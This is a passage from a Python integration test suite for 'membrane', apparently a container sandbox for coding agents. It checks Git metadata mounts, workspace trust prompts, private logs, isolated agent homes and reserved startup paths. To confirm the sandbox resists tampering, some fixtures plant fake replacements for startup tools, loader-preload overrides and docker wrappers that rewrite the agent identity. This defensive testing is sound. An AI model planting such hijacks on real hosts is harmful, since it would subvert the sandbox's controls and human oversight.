print('PASS git-meta history, source edits and metadata ' + sys.argv[5], flush=True)
p['gate']()
''', str(repo), str(metadata), str(sibling), str(directory), mode]
        with Session(ctx, launch, command,
                     env=dict(ctx.environment, PWD=str(launch))) as session:
            session.wait_for('ready')
            agent = inspect(ctx, 'membrane-agent-' + session.id)
            expected = {str(directory): True, str(metadata): mode == 'rw'}
            selected = [m for m in agent['Mounts'] if m['Source'] in
                        {str(path) for path in (repo, workspace, external, sibling, metadata)}]
            check(ctx, len(selected) == len(expected)
                  and {m['Destination'] for m in selected} == set(expected)
                  and all(m['Source'] == m['Destination'] and m['RW'] == expected[m['Source']] for m in selected),
                  f'38 git-meta {directory.name} {mode}: only workspace and common metadata binds')
            session.release()
            output = session.wait()
            ctx.output.extend(line for line in output.splitlines() if line.startswith('PASS '))
        for name in ('ready', 'continue'):
            (directory / name).unlink()
        check(ctx, 'conflicting mount modes' not in output
              and (directory / 'tracked').read_text() == 'metadata-only edit\n',
              f'38 git-meta {directory.name} {mode}: source writeback without overlap warnings')
    check(ctx, (metadata / 'refs/heads/git-meta-write').read_text().strip()
          == run(ctx, [*git, '-C', str(repo), 'rev-parse', 'HEAD']).stdout.strip(),
          '38 git-meta rw persists Git metadata writes on host')

    # Bare metadata equals the implicit workspace. The ro request must reach
    # both mount and inode enforcement even when combined with git-root: rw.
    bare = ctx.workdir.resolve() / 'bare repo.git'
    run(ctx, [*git, 'clone', '--bare', str(repo), str(bare)])
    copy_policy_workload(bare)
    (bare / '.membrane.yaml').write_text(json.dumps({
        'mounts': [{'type': 'git-meta', 'mode': 'ro'}, {'type': 'git-root', 'mode': 'rw'}]}))
    result = membrane(ctx, ['sudo', 'python3', '-c', '''import os, runpy, subprocess
from pathlib import Path
p = runpy.run_path('policy-workload.py')
assert os.statvfs('.').f_flag & os.ST_RDONLY
assert subprocess.check_output(['git', 'log', '-1', '--format=%s'], text=True).strip() == 'fixture'
p['access']('HEAD', False, readonly_mount=True)
p['denied']('bare metadata creation', lambda: Path('new').touch(), readonly_mount=True)
result = subprocess.run(['git', 'update-ref', 'refs/heads/must-not-exist', 'HEAD'], text=True, capture_output=True)
assert result.returncode != 0 and any(message in result.stderr for message in
                                    ('Permission denied', 'Read-only file system')), result
'''], cwd=bare)
    ctx.output.extend(line for line in result.stdout.splitlines() if line.startswith('PASS '))
    check(ctx, result.stderr.count('membrane: warning: conflicting mount modes') == 1
          and f'conflicting mount modes for {json.dumps(str(bare))}' in result.stderr
          and 'using ro' in result.stderr,
          '38 combined selectors in bare workspace resolve readonly with one warning')

    nonrepo = ctx.workdir.resolve() / 'not a repository'
    nonrepo.mkdir()
    # A test HOME under a checkout must not turn this non-repo fixture into
    # a request to enroll the entire checkout and other tests' live logs.
    env = dict(ctx.environment, GIT_CEILING_DIRECTORIES=str(nonrepo.parent))
    check(ctx, run(ctx, ['git', 'rev-parse', '--git-dir'], cwd=nonrepo, env=env,
                   expected=None).returncode == 128, '38 ordinary workspace has no enclosing Git repository')
    for kinds in (('git-meta',), ('git-root',), ('git-meta', 'git-root')):
        mounts = [{'type': kind, 'mode': 'ro'} for kind in kinds]
        (nonrepo / '.membrane.yaml').write_text(json.dumps({'mounts': mounts}))
        result = membrane(ctx, ['echo', 'workload-started'], cwd=nonrepo, env=env)
        check(ctx, 'workload-started' in result.stdout, f'38 {", ".join(kinds)} skipped outside a repository')


def group_39(ctx):
    ctx.trust_fixtures = False
    workspace = (ctx.workdir / 'primary workspace').resolve()
    workspace.mkdir()
    shared = ctx.workdir.resolve() / 'additional mount'
    shared.mkdir()
    path = workspace / '.membrane.yaml'
    state = Path(ctx.environment['HOME']) / '.membrane'
    store = state / 'trusted-workspaces.yaml'
    (state / 'config.yaml').write_text('''args: [-e, TRUST_GLOBAL=loaded]
allow: [192.0.2.0/24]
deny: [192.0.2.128/25]
dns_resolver: 9.9.9.9
ssl_insecure: true
''')
    ctx.environment['TRUST_HOST_VALUE'] = 'expanded'
    options = ['--arg=-e', '--arg=TRUST_CLI=loaded', '--sealed=cli-secret',
               '--allow=203.0.113.0/24']
    for name in ('cli-secret', 'workspace-secret', 'workspace-readonly'):
        (workspace / name).write_text('fixture\n')

    def probe(version='', global_enabled=False):
        return ['python3', '-c', '''import errno, os, sys
from pathlib import Path
version, global_enabled, shared = sys.argv[1:]
assert os.getenv('TRUST_CLI') == 'loaded'
assert os.getenv('TRUST_GLOBAL', '') == global_enabled
assert os.getenv('TRUST_WORKSPACE', '') == version
assert Path(shared).is_dir() == bool(version)
for name, denied, mode in (('cli-secret', True, 'r'),
                           ('workspace-secret', bool(version), 'r'),
                           ('workspace-readonly', bool(version), 'a')):
    try:
        with open(name, mode): pass
    except OSError as error:
        assert denied and error.errno in (errno.EACCES, errno.EPERM, errno.EROFS), (name, error)
    else:
        assert not denied, name
print('trust-probe-ok', flush=True)
''', version, 'loaded' if global_enabled else '', str(shared)]

    def choose(answer, command, *, directory=workspace, extra=(), expected=0):
        with Session(ctx, directory, command, terminal=True,
                     options=[*options, *extra]) as session:
            deadline = time.monotonic() + 90
            while 'Trust this workspace config? [y/n/p] ' not in session.output():
                if session.process.poll() is not None or time.monotonic() > deadline:
                    raise TestFailure('39 did not reach trust prompt\n' + session.details('trust prompt'))
                time.sleep(0.1)
            text = session.output()
            check(ctx, str(directory / '.membrane.yaml') in text
                  and 'host-side arguments, environment expansion, and additional mounts' in text
                  and 'including future changes' in text, '39 prompt explains path and trust consequences')
            os.write(session.terminal[0], answer)
            return session.wait(expected=expected)

    # A missing config must not even consult an unusable trust store.
    with Session(ctx, workspace, probe(), terminal=True, options=options) as session:
        output = session.wait()
    check(ctx, 'workspace config' not in output and not store.exists(),
          '39 missing config: no prompt or trust-store creation')
    store.mkdir()
    membrane(ctx, probe(), cwd=workspace, options=options)
    store.rmdir()

    contents = json.dumps({'args': ['-e', 'TRUST_WORKSPACE=$TRUST_HOST_VALUE'],
                           'mounts': [{'path': str(shared)}],
                           'sealed': ['workspace-secret'], 'readonly': ['workspace-readonly'],
                           'allow': ['198.51.100.0/24'], 'deny': ['198.51.100.128/25'],
                           'dns_resolver': '8.8.8.8', 'ssl_insecure': False})
    path.write_text(contents)
    result = membrane(ctx, probe(global_enabled=True), cwd=workspace, input='y\n',
                      options=[*options, '--no-global-config=false'])
    check(ctx, 'ignoring untrusted workspace config' in result.stderr
          and 'restrictions and permissions' in result.stderr
          and 'Trust this workspace config?' not in result.stderr and not store.exists(),
          '39 piped approval ignored; global and CLI survive; workspace args, mounts and restrictions omitted')
    for answer in (b'n\n', b'\n', b'unknown\n', b'\x04'):
        choose(answer, probe())
        check(ctx, not store.exists(), '39 decline, empty, unknown or EOF creates no trust')

    # Preserve an unrelated, test-owned decision through declines and approvals.
    other = ctx.workdir.resolve() / 'other/.membrane.yaml'
    original_store = 'trusted:\n  - path: ' + json.dumps(str(other)) + '\n    permanent: true\n'
    store.write_text(original_store)
    choose(b'n\n', probe())
    check(ctx, store.read_text() == original_store, '39 n leaves existing trust unchanged')
    choose(b'y\n', probe('expanded', True), extra=['--no-global-config=false'])
    first_hash = 'sha256:' + hashlib.sha256(os.fsencode(path) + b'\0' + path.read_bytes()).hexdigest()
    saved = store.read_bytes()
    check(ctx, first_hash in saved.decode() and str(other) in saved.decode()
          and saved.decode().count('path:') == 2 and store.stat().st_mode & 0o777 == 0o600,
          '39 y records path-and-byte hash, preserves other entries and writes mode 0600')
    result = membrane(ctx, probe('expanded'), cwd=workspace, options=options)
    check(ctx, 'workspace config' not in result.stderr, '39 unchanged version loads without TTY, including with no-global-config')

    # A trusted workspace can override DNS, but only global config sets ssl_insecure.
    with Session(ctx, workspace, ['bash', '-c', 'touch ready; while [ ! -f continue ]; do sleep .1; done'],
                 options=['--no-global-config=false', *options]) as session:
        session.wait_for('ready')
        handler = inspect(ctx, 'membrane-handler-' + session.id)
        rules = json.loads(run(ctx, ['docker', 'exec', 'membrane-handler-' + session.id,
                                     'cat', '/etc/membrane/network-rules.json']).stdout)
        check(ctx, [r['cidr'] for r in rules['allow']] == ['192.0.2.0/24', '198.51.100.0/24', '203.0.113.0/24']
              and [r['cidr'] for r in rules['deny']] == ['192.0.2.128/25', '198.51.100.128/25']
              and 'MEMBRANE_DNS_RESOLVER=8.8.8.8' in handler['Config']['Env']
              and 'MEMBRANE_SSL_INSECURE=true' in handler['Config']['Env'],
              '39 merged rules, trusted workspace DNS and global ssl_insecure')
        session.release()
        session.wait()

    path.write_text(contents + '\n# byte change\n')
    result = membrane(ctx, probe(), cwd=workspace, options=options)
    check(ctx, 'ignoring untrusted' in result.stderr and store.read_bytes() == saved,
          '39 byte change rejected without TTY and leaves trust unchanged')
    choose(b'n\n', probe())
    check(ctx, store.read_bytes() == saved, '39 n preserves previous version trust')
    choose(b'y\n', probe('expanded'))
    second_hash = 'sha256:' + hashlib.sha256(os.fsencode(path) + b'\0' + path.read_bytes()).hexdigest()
    check(ctx, second_hash in store.read_text() and first_hash not in store.read_text()
          and store.read_text().count('path:') == 2 and str(other) in store.read_text(),
          '39 renewed approval replaces the version and preserves other entries')
    relocated = ctx.workdir.resolve() / 'relocated'
    shutil.copytree(workspace, relocated)
    result = membrane(ctx, probe(), cwd=relocated, options=options)
    check(ctx, 'ignoring untrusted' in result.stderr, '39 same contents at another path require trust')

    path.write_text(contents + '\n# permanent approval\n')
    choose(b'p\n', probe('expanded'))
    check(ctx, 'sha256:' not in store.read_text() and store.read_text().count('permanent: true') == 2,
          '39 p replaces version trust with permanent path trust')
    path.write_text(contents.replace('$TRUST_HOST_VALUE', 'future'))
    result = membrane(ctx, probe('future'), cwd=workspace, options=options)
    check(ctx, 'workspace config' not in result.stderr, '39 permanent trust loads future edits without TTY')

    for invalid, message in (('unknown_key: true\n', 'field unknown_key not found'),
                             ('deny: [null]\n', 'missing destination'),
                             ('mounts: [{path: ., type: git-root}]\n', 'specify exactly one'),
                             ('mounts: [{path: ., mode: read}]\n', 'invalid mode')):
        path.write_text(invalid)
        result = membrane(ctx, ['echo', 'workload-started'], cwd=workspace, expected=None)
        check(ctx, result.returncode != 0 and message in result.stderr and str(path) in result.stderr
              and 'workload-started' not in result.stdout, '39 approved config retains strict validation: ' + message)
    # Invalid values, host Git discovery and missing mount paths stay behind the gate.
    store.write_text(original_store)
    for kind in ('git-root', 'git-meta'):
        path.write_text(f'mounts: [{{type: {kind}}}, {{path: /nonexistent-membrane-trust-mount}}]\nargs: [--invalid-trust-option]\n')
        membrane(ctx, probe(), cwd=workspace, options=options)
    path.write_text('unknown_key: true\n')
    membrane(ctx, probe(), cwd=workspace, options=options)

    for bad, message in (('trusted: [', 'invalid YAML'),
                         ('unrecognized: []\n', 'field unrecognized not found'),
                         ('trusted: [{path: relative, permanent: true}]\n', 'path must be'),
                         ('trusted: [{path: "' + str(path) + '", hash: nope}]\n', 'invalid SHA-256'),
                         (original_store + original_store.split('trusted:\n')[1], 'duplicate workspace'),
                         (original_store + '---\ntrusted: []\n', 'single YAML document')):
        store.write_text(bad)
        result = membrane(ctx, ['echo', 'workload-started'], cwd=workspace, expected=None)
        check(ctx, result.returncode != 0 and str(store) in result.stderr and message in result.stderr
              and store.read_text() == bad and 'workload-started' not in result.stdout,
              '39 malformed trust store fails without overwriting: ' + message)
    store.unlink()
    store.mkdir()
    result = membrane(ctx, ['true'], cwd=workspace, expected=None)
    check(ctx, result.returncode != 0 and 'read workspace trust file' in result.stderr,
          '39 unreadable trust store fails clearly')
    store.rmdir()
    # A parent directory without write permission blocks persistence even though
    # the missing store was readable. Restore it so artifact cleanup still works.
    path.write_text(contents)
    state.chmod(0o500)
    try:
        if os.geteuid() != 0:
            output = choose(b'y\n', ['echo', 'workload-started'], expected=1)
            check(ctx, 'write workspace trust file' in output and 'workload-started' not in output
                  and not store.exists(), '39 persistence failure stops loading')
        else:
            ctx.output.append('SKIP 39 persistence permission failure: running as root')
    finally:
        state.chmod(0o700)
    check(ctx, not list(state.glob('.trusted-workspaces-*')), '39 no temporary trust files left behind')


def group_40(ctx):
    # Retained diagnostics must stay private and separate from disposable inputs,
    # including when one of two live sessions finishes.
    state = Path(ctx.environment["HOME"]) / ".membrane"
    command = ["python3", "-c", """from pathlib import Path
import time
for i in range(3000):
    Path('/tmp/session-path-event-' + str(i)).write_text(str(i))
Path('ready').touch()
while not Path('continue').exists():
    time.sleep(.1)
"""]
    with ExitStack() as stack:
        active = []
        # A CLI prefix overrides the workspace without renaming the logs or shared resource types.
        for name, prefix, options in (("output-a", "project-", []),
                                      ("output-b", "cli.1-", ["--name-prefix=cli.1"])):
            directory = ctx.workdir / name
            directory.mkdir()
            (directory / "protected").write_text("fixture")
            (directory / ".membrane.yaml").write_text("readonly: [protected]\nname_prefix: project\n")
            session = stack.enter_context(Session(ctx, directory, command, options=options))
            session.wait_for("ready")
            root = state / "sessions" / session.id
            for path in (root, root / "logs", root / "runtime"):
                check(ctx, path.is_dir() and path.stat().st_mode & 0o777 == 0o700,
                      name + ": private " + path.name)
            runtime_files = {p.name for p in (root / "runtime").iterdir()}
            check(ctx, all(any(p.startswith(prefix) for p in runtime_files) for prefix in
                           ("membrane-instructions-", "membrane-network-rules-", "membrane-policy-")),
                  name + ": generated inputs belong to the session")
            agent = inspect(ctx, prefix + "membrane-agent-" + session.id)
            inspect(ctx, prefix + "membrane-handler-" + session.id)
            check(ctx, all(m["Source"] not in (str(root), str(root.parent), str(root / "runtime"))
                           for m in agent["Mounts"]), name + ": session directories are not agent mounts")
            log = root / "logs" / ("membrane-handler-" + session.id + ".log")
            deadline = time.monotonic() + 10
            while time.monotonic() < deadline and not (log.exists() and log.stat().st_size):
                time.sleep(.1)
            check(ctx, log.stat().st_size > 0 and session.process.poll() is None, name + ": diagnostics arrive live")
            check(ctx, log.stat().st_mode & 0o777 == 0o600 and log.stat().st_uid == os.getuid(),
                  name + ": host owns private output file")
            active.append((session, root, log.with_suffix(".log.gz"), prefix))

        first, first_root, first_log, _ = active[0]
        second, second_root, _, _ = active[1]
        check(ctx, first.id != second.id, "concurrent sessions have distinct identities")
        first.release()
        first.wait()
        retained = first_log.read_bytes()
        check(ctx, not (first_root / "runtime").exists() and (second_root / "runtime").is_dir()
              and second.process.poll() is None, "cleanup removes only the completed session's runtime")
        second.release()
        second.wait()
        check(ctx, first_log.read_bytes() == retained, "later cleanup preserves earlier output")
        for session, root, path, prefix in active:
            cleaned(ctx, session, prefix)
            check(ctx, not (root / "runtime").exists(), "completed runtime removed")
            with gzip.open(path, "rt") as stream:
                log = stream.read()
            # A local TCP readiness probe could fail SO_ORIGINAL_DST just
            # after startup and leave this run green despite the race.
            check(ctx, "Handler ready." in log and "Transparent mode failure" not in log,
                  "compressed handler log confirms clean transparent proxy startup")
            check(ctx, path.stat().st_mode & 0o777 == 0o600, "compressed diagnostics remain private")
            check(ctx, not list((root / "logs").glob("*.jsonl.gz")), "no session syscall trace")

    check(ctx, not (state / "tmp").exists() and not (state / "trace").exists()
          and all(p.name.startswith("build-") for p in (state / "logs").glob("*")),
          "only installation build logs may use the shared log directory")


def group_41(ctx):
    # Actual concurrent agents must have independent private homes even in the
    # same workspace. Nested live mounts must win without copy/chown writeback.
    state = Path(ctx.environment['HOME']) / '.membrane'
    template = state / 'agent-root'
    home = template / 'home/agent'
    home.mkdir(parents=True)
    workspace = ctx.workdir / 'workspace'
    workspace.mkdir()
    source = ctx.workdir / 'external template source'
    source.mkdir()
    (source / 'seed').write_text('first')
    source.chmod(0o700)
    (source / 'seed').chmod(0o600)
    (source / 'tool').write_text('#!/bin/sh\nprintf template-tool')
    (source / 'tool').chmod(0o750)
    (home / 'imported').symlink_to(source, target_is_directory=True)
    (home / 'empty').mkdir(mode=0o750)
    extra = template / 'opt/template-fixture'
    extra.mkdir(parents=True)
    (extra / 'config').write_text('outside home')
    # These tools are not invoked by trusted startup: mkdir/dirname are build
    # helpers, and the other names are unused aliases of absolute invocations.
    # Replacements must be copied successfully and run only as workload code.
    custom_tools = ('/usr/bin/mkdir', '/usr/bin/dirname', '/usr/sbin/python3',
                    '/usr/bin/capsh', '/usr/bin/gosu')
    for name in custom_tools:
        tool = template / name.lstrip('/')
        tool.parent.mkdir(parents=True, exist_ok=True)
        tool.write_text('#!/bin/sh\nif [ "$(id -u)" = 0 ]; then\n'
                        '  echo intercepted > /startup-tool-intercepted\n  exit 97\nfi\n'
                        'printf workload-only-customization')
        tool.chmod(0o755)
    # ldconfig inputs are inert until the workload invokes ldconfig; startup
    # must continue using the image's protected loader cache and preload file.
    for name in ('etc/ld.so.conf', 'etc/ld.so.conf.d/membrane-fixture.conf'):
        file = template / name
        file.parent.mkdir(parents=True, exist_ok=True)
        file.write_text('/opt/template-fixture\n')
    # Dangling legacy paths would abort startup if any old implicit read remained.
    for name in ('home', 'AGENTS.md'):
        (state / name).symlink_to('unused-legacy-' + name)
    shared = ctx.workdir / 'shared'
    shared.mkdir()
    (shared / 'readonly').mkdir()
    (shared / 'marker').write_text('host shared')
    readonly = ctx.workdir / 'readonly'
    readonly.mkdir()
    (readonly / 'marker').write_text('host readonly')
    host_file = ctx.workdir / 'host-file'
    host_file.write_text('host file')
    codex = ctx.workdir / 'explicit-codex'
    codex.mkdir()
    (codex / 'AGENTS.md').write_text('explicit Codex')
    guidance = ctx.workdir / 'explicit-guidance'
    guidance.mkdir()
    (guidance / 'AGENTS.md').write_text('explicit guidance')
    for name in ('shared/marker', 'shared/not-on-host', 'shared/readonly/marker',
                 'mounted-file', '.codex/AGENTS.md'):
        file = home / name
        file.parent.mkdir(parents=True, exist_ok=True)
        file.write_text('masked template')
    args = ['--mount', f'type=bind,src={shared},dst=/home/agent/shared',
            '--mount', f'type=bind,src={readonly},dst=/home/agent/shared/readonly,readonly',
            '-v', f'{host_file}:/home/agent/mounted-file:ro',
            '--volume', f'{codex}:/home/agent/.codex:ro',
            '--mount', f'type=bind,src={guidance},dst=/etc/membrane,readonly']
    (workspace / '.membrane.yaml').write_text(json.dumps({'args': args}))
    originals = {}
    for root in (shared, readonly, host_file, codex, guidance):
        for file in [root, *(root.rglob('*') if root.is_dir() else [])]:
            stat = file.stat()
            originals[file] = (stat.st_uid, stat.st_gid, stat.st_mode,
                               file.read_bytes() if file.is_file() else None)
    command = ['/usr/bin/python3', '-c', r'''import errno, os, subprocess, sys, time
from pathlib import Path
name, revision, tools = sys.argv[1:]
home = Path('/home/agent')
assert os.getuid() != 0
assert (home / 'imported').stat().st_mode & 0o777 == 0o700
assert (home / 'imported/seed').stat().st_mode & 0o777 == 0o600
assert (home / 'imported/seed').read_text() == revision
assert not (home / 'imported').is_symlink()
assert (home / 'empty').stat().st_mode & 0o777 == 0o750
assert (home / 'imported/tool').stat().st_mode & 0o777 == 0o750
assert subprocess.check_output([str(home / 'imported/tool')]) == b'template-tool'
assert Path('/opt/template-fixture/config').read_text() == 'outside home'
assert not Path('/startup-tool-intercepted').exists(), 'custom tool intercepted trusted startup'
for tool in tools.split():
    assert subprocess.check_output([tool]) == b'workload-only-customization'
for config_path in ('/etc/ld.so.conf', '/etc/ld.so.conf.d/membrane-fixture.conf'):
    assert Path(config_path).read_text() == '/opt/template-fixture\n'
private = home / 'session-private'
assert not private.exists(), 'state leaked from another session'
private.write_text(name)
assert private.stat().st_uid == os.getuid()
(home / 'imported/seed').write_text(name)
assert (home / '.codex/AGENTS.md').read_text() == 'explicit Codex'
assert Path('/etc/membrane/AGENTS.md').read_text() == 'explicit guidance'
assert not (home / 'shared/not-on-host').exists()
assert (home / 'shared/marker').read_text() == 'host shared'
for file, expected in ((home / 'mounted-file', 'host file'),
                       (home / 'shared/readonly/marker', 'host readonly')):
    assert file.read_text() == expected
    assert os.statvfs(file).f_flag & os.ST_RDONLY
    try:
        file.write_text('must fail')
    except OSError as error:
        # The guest can reject by ownership before the mount check.
        assert error.errno in (errno.EROFS, errno.EACCES), error
    else:
        raise AssertionError('readonly mount accepted a write')
(home / ('shared/' + name)).write_text(name)
Path(name + '-ready').touch()
while not Path(name + '-continue').exists():
    time.sleep(.02)
assert private.read_text() == name
assert (home / 'imported/seed').read_text() == name
if name == 'a':
    assert (home / 'shared/b').read_text() == 'b'
if name == 'b':
    assert (home / 'shared/a').read_text() == 'a'
Path(name + '-completed').touch()
''']
    with ExitStack() as stack:
        sessions = []
        for name in ('a', 'b'):
            session = stack.enter_context(Session(ctx, workspace, [*command, name, 'first', ' '.join(custom_tools)],
                                                  name=name))
            session.wait_for(name + '-ready')
            agent = inspect(ctx, 'membrane-agent-' + session.id)
            check(ctx, not agent['HostConfig']['AutoRemove']
                  and all(m['Destination'] != '/home/agent' for m in agent['Mounts']),
                  name + ': private home and explicit container removal')
            check(ctx, all(m['Source'] not in (str(template), str(state / 'home'), str(state / 'AGENTS.md'))
                           for m in agent['Mounts']), name + ': no template or legacy mount')
            check(ctx, 'legacy ~/.membrane/' not in session.output(), name + ': no legacy migration notice')
            check(ctx, 'Built membrane-agent' not in session.output(), name + ': no forced image rebuild')
            sessions.append(session)

        # Use an independent session for every identity. A running runsc
        # sandbox has consumed the interfaces in its namespace holder.
        # Override only the test identity and create a competing workspace
        # owner before initialization, without touching host permissions.
        wrapper = ctx.workdir / 'identity-bin'
        wrapper.mkdir()
        (wrapper / 'docker').write_text(f'''#!{sys.executable}
import os, sys
args = sys.argv[1:]
if args[0] == "create":
    args = ["MEMBRANE_AGENT_ID=23457:" + os.environ["TEST_GID"]
            if a.startswith("MEMBRANE_AGENT_ID=") else a for a in args]
os.execv({shutil.which('docker')!r}, ["docker"] + args)
''')
        (wrapper / 'docker').chmod(0o755)
        env = isolated_home(ctx, ctx.workdir / 'identity-home')
        env['PATH'] = str(wrapper) + os.pathsep + env['PATH']
        for uid, gid in ((65534, 23457), (23456, 23457), (0, 20)):
            identity = ctx.workdir / f'identity-{uid}'
            identity.mkdir()
            (identity / '.membrane.yaml').write_text(json.dumps({'args': [
                '--mount', f'type=bind,src={host_file},dst=/home/agent/.bashrc,readonly',
                '--tmpfs', f'/identity-workspace:uid={uid},gid={uid},mode=0755',
                '--tmpfs', '/shared:mode=0777', '--workdir', '/identity-workspace']}))
            result = membrane(ctx, ['python3', '-c', '''import grp, os, pwd, subprocess, sys
from pathlib import Path
gid = int(sys.argv[1])
assert Path.cwd() == Path('/identity-workspace') and Path('.').stat().st_uid == int(sys.argv[2])
assert os.getuid() == 23457 and os.getgid() == gid
assert [u.pw_name for u in pwd.getpwall() if u.pw_uid == os.getuid()] == ['agent']
assert [g.gr_name for g in grp.getgrall() if g.gr_gid == gid] == ['dialout' if gid == 20 else 'agent']
assert not os.access('.', os.W_OK)
shared = Path('/shared/write')
shared.touch()
assert (shared.stat().st_uid, shared.stat().st_gid) == (os.getuid(), gid)
assert Path.home() == Path('/home/agent')
Path.home().joinpath('ordinary-write').write_text('private')
assert subprocess.check_output(['sudo', '-n', 'id', '-u'], text=True).strip() == '0'
print('identity-and-sudo-ok')
''', str(gid), str(uid)], cwd=identity, env=dict(env, TEST_GID=str(gid)))
            check(ctx, 'identity-and-sudo-ok' in result.stdout,
                  f'workspace UID {uid}: unique agent identity, writable home and passwordless sudo')
        (source / 'seed').write_text('later')
        for name, session in zip(('a', 'b'), sessions):
            session.release(name + '-continue')
            session.wait()
            check(ctx, (workspace / (name + '-completed')).stat().st_uid == os.getuid(),
                  name + ': private changes isolated; workspace and shared writes live')
            cleaned(ctx, session)
    with Session(ctx, workspace, [*command, 'later', 'later', ' '.join(custom_tools)],
                 name='later') as session:
        session.wait_for('later-ready')
        session.release('later-continue')
        session.wait()
        cleaned(ctx, session)
    for file, expected in originals.items():
        stat = file.stat()
        check(ctx, (stat.st_uid, stat.st_gid, stat.st_mode,
                    file.read_bytes() if file.is_file() else None) == expected,
              'copy and private ownership leave host object unchanged: ' + file.name)
    check(ctx, (source / 'seed').read_text() == 'later' and (home / 'imported').is_symlink()
          and not (home / 'session-private').exists() and not (shared / 'not-on-host').exists(),
          'no private writes reach template, link target or masked host tree')
    check(ctx, all(os.readlink(state / name) == 'unused-legacy-' + name for name in ('home', 'AGENTS.md')),
          'legacy originals untouched and unread')
    check(ctx, True, 'build-only helpers, unused executable aliases and ldconfig inputs can be customized')

    # Destination rejection must happen before the user command, and teardown
    # must remove a created agent even though automatic removal is disabled.
    # Negative controls retain the actual executables used by CA setup, private
    # ownership adjustment, capability dropping, user switching and nested Docker.
    for name in ('bin/membrane-copy-sentinel', 'etc/passwd', 'usr/bin/cp',
                 'usr/sbin/usermod', 'usr/sbin/groupmod', 'usr/sbin/capsh', 'usr/sbin/gosu',
                 'usr/bin/runc', 'usr/sbin/iptables-legacy', 'etc/ld.so.preload'):
        bad = template / name
        bad.parent.mkdir(parents=True, exist_ok=True)
        bad.write_text('must not install')
        directory = ctx.workdir / ('failed-copy-' + bad.name)
        directory.mkdir()
        try:
            with Session(ctx, directory, ['touch', 'workload-started']) as session:
                output = session.wait(expected=1)
                check(ctx, 'prepare agent filesystem' in output and not (directory / 'workload-started').exists(),
                      name + ': failed copy never starts workload')
                if not name.startswith('bin/'):
                    check(ctx, '/' + name in output and 'reserved for Membrane startup' in output,
                          name + ': reports requested destination and reservation')
                cleaned(ctx, session)
        finally:
            bad.unlink()
            # Remove the empty /bin overlay before the next collision case.
            if name.startswith('bin/'):
                bad.parent.rmdir()
    # Raw mounts must not hide startup tools or their manifest, including an
    # ancestor mount of the manifest. Existing copy tests cover image aliases.
    for destination, protected in (('/usr/sbin/cp', '/usr/sbin/cp'),
                                   ('/usr/local/share/membrane', '/usr/local/share/membrane/startup-paths')):
        directory = ctx.workdir / ('failed-mount-' + Path(destination).name)
        directory.mkdir()
        (directory / '.membrane.yaml').write_text(json.dumps({'args': ['--tmpfs', destination]}))
        with Session(ctx, directory, ['touch', 'workload-started']) as session:
            output = session.wait(expected=1)
            check(ctx, destination in output and protected in output and 'reserved Membrane startup path' in output
                  and not (directory / 'workload-started').exists(), 'startup mount collision: ' + destination)
            cleaned(ctx, session)
    check(ctx, not list((state / 'sessions').glob('*/runtime')), 'all private preparation state cleaned up')


def group_42(ctx):
    # Observe writes before exit, then interrupt one of two live sessions.
    # A shutdown export or shared state would fail at least one observation.
    state = Path(ctx.environment['HOME']) / '.membrane'
    template = state / 'agent-root'
    codex = template / 'home/agent/.codex'
    codex.mkdir(parents=True, mode=0o700)
    (codex / 'AGENTS.md').write_text('local')
    seed = codex / 'seed'
    seed.write_text('seed')
    seed.chmod(0o600)
    (template / 'opt').mkdir()
    (template / 'opt/report').write_text('initial')
    (template / 'opt/report').chmod(0o600)
    (template / 'home/agent/ephemeral').write_text('reset')
    explicit = ctx.workdir / 'explicit'
    explicit.mkdir()
    (explicit / 'marker').write_text('host')
    wrapper = ctx.workdir / 'bin'
    wrapper.mkdir()
    (wrapper / 'docker').write_text("""#!/bin/sh
if [ "$1" = export ]; then touch "$EXPORT_MARKER"; exit 99; fi
exec "$REAL_DOCKER" "$@"
""")
    (wrapper / 'docker').chmod(0o755)
    env = dict(ctx.environment, PATH=str(wrapper) + os.pathsep + ctx.environment['PATH'],
               EXPORT_MARKER=str(wrapper / 'exported'), REAL_DOCKER=shutil.which('docker'))
    (state / 'config.yaml').write_text('persist: [/home/agent/.codex/, /opt/report]\n')
    workspace = ctx.workdir / 'workspace'
    workspace.mkdir()
    with Session(ctx, workspace, ['cat', '/home/agent/ephemeral'], name='private', env=env) as session:
        check(ctx, 'reset' in session.wait() and not (state / 'sessions' / session.id / 'artifacts').exists(),
              'no global config keeps template initialization without implicit persistence')
    (workspace / '.membrane.yaml').write_text(json.dumps({
        'persist': ['/home/agent/.codex/empty', '/opt/results/', '/opt/results/nested/', '/opt/new',
                    '/opt/unused/', '/opt/unused-file', '/parent/', '/live/subdir/'],
        'args': ['--mount', f'type=bind,src={explicit},dst=/parent/child,readonly',
                 '-v', f'{explicit}:/live:ro'],
        'readonly': ['protected']}))
    (workspace / 'protected').write_text('host')
    command = ['python3', '-c', r'''import errno, os, sys, time
from pathlib import Path
name = sys.argv[1]
home = Path.home()
state = home / '.codex'
seed = state / 'seed'
assert seed.read_text() == 'seed' and (state / 'empty').read_bytes() == b''
assert not (state / 'live').exists() and not (home / '.cache/session-only').exists()
assert (home / 'ephemeral').read_text() == 'reset'
(home / 'ephemeral').write_text(name)
(home / '.cache').mkdir(exist_ok=True)
(home / '.cache/session-only').touch()
assert (state / 'AGENTS.md').read_text() == 'local\n\n' + Path('/etc/membrane/AGENTS.md').read_text()
for p, code in [(state/'AGENTS.md',errno.EROFS),(Path('protected'),errno.EPERM)]:
    try:
        p.write_text('bad')
    except OSError as e:
        assert e.errno == code or (p == Path("protected") and e.errno in (errno.EACCES,errno.EROFS)), e
    else:
        raise AssertionError(p)
assert Path('/parent/child/marker').read_text() == Path('/live/marker').read_text() == 'host'
assert Path('/opt/report').read_text() == 'initial' and Path('/opt/new').read_bytes() == b''
# Desktop synthesizes guest ownership. Test actual access and check
# ownership independently on the host for every persistent file below.
assert os.getuid() != 0
for p in [state,seed,Path('/opt/report'),Path('/opt/new'),Path('/opt/results')]:
    owner = (p.stat().st_uid,p.stat().st_gid)
    assert owner == (os.getuid(),os.getgid()) or (sys.argv[2]=='darwin' and owner==(0,0)), (p,owner)
    assert os.access(p,os.R_OK|os.W_OK,effective_ids=True), p
import subprocess
assert Path.home() == Path('/home/agent')
assert subprocess.check_output(['codex','features','list'],env=dict(os.environ,CODEX_HOME=str(state)))
(state/'private').mkdir(mode=0o700)
(state/'private/draft').write_text(name)
os.replace(state/'private/draft',state/'private/state')
assert (state/'private/state').read_text()==name
(state/'discard').touch()
(state/'discard').unlink()
for p in [seed,state/'live',Path('/opt/report'),Path('/opt/new'),Path('/opt/results/nested/out')]:
    p.write_text(name)
